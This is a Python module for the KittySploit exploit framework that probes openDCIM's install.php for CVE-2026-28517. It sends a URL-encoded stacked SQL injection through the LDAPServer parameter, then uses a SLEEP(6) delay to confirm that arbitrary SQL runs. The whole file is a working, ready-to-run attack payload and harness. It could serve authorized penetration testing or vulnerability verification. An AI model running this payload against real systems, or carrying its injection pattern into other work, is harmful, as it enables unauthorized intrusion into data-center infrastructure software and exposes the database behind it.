#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-28517 — openDCIM install.php SQL time probe."""

from __future__ import annotations

import time

from kittysploit import *
from lib.protocols.http.http_client import Http_client

_PAYLOAD = (
    "ldapaction=Set&LDAPServer=%22+WHERE+1%3D0%3B+SELECT+IF((SELECT+COUNT(*)+FROM+fac_Config)"
    "%3E0%2CSLEEP(6)%2C0)%3B+--+"
)


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "openDCIM CVE-2026-28517 SQLi probe",
        "description": "Time-based SQLi on install.php LDAPServer parameter.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-28517"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-28517"],
        "tags": ["opendcim", "sqli", "cve-2026-28517", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["risk_signals"],
            "chain": {
                "suggested_followups": [
                    "scanner/http/opendcim_cve_2026_28516_detect",
                ],
            },
        },
    }

    def run(self):
        start = time.monotonic()
        r = self.http_request(
            "POST",
            "/install.php",
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            data=_PAYLOAD,
            allow_redirects=False,
            timeout=25,
        )
        elapsed = time.monotonic() - start
        if not r or int(r.status_code or 0) not in (200, 302):
            print_error("install.php POST failed")
            return False
        if elapsed < 6:
            print_error(f"Delay {elapsed:.1f}s below threshold")
            return False
        print_success(f"openDCIM SQLi delay {elapsed:.1f}s")
        self.set_info(severity="critical", cve="CVE-2026-28517", delay_s=round(elapsed, 2))
        return True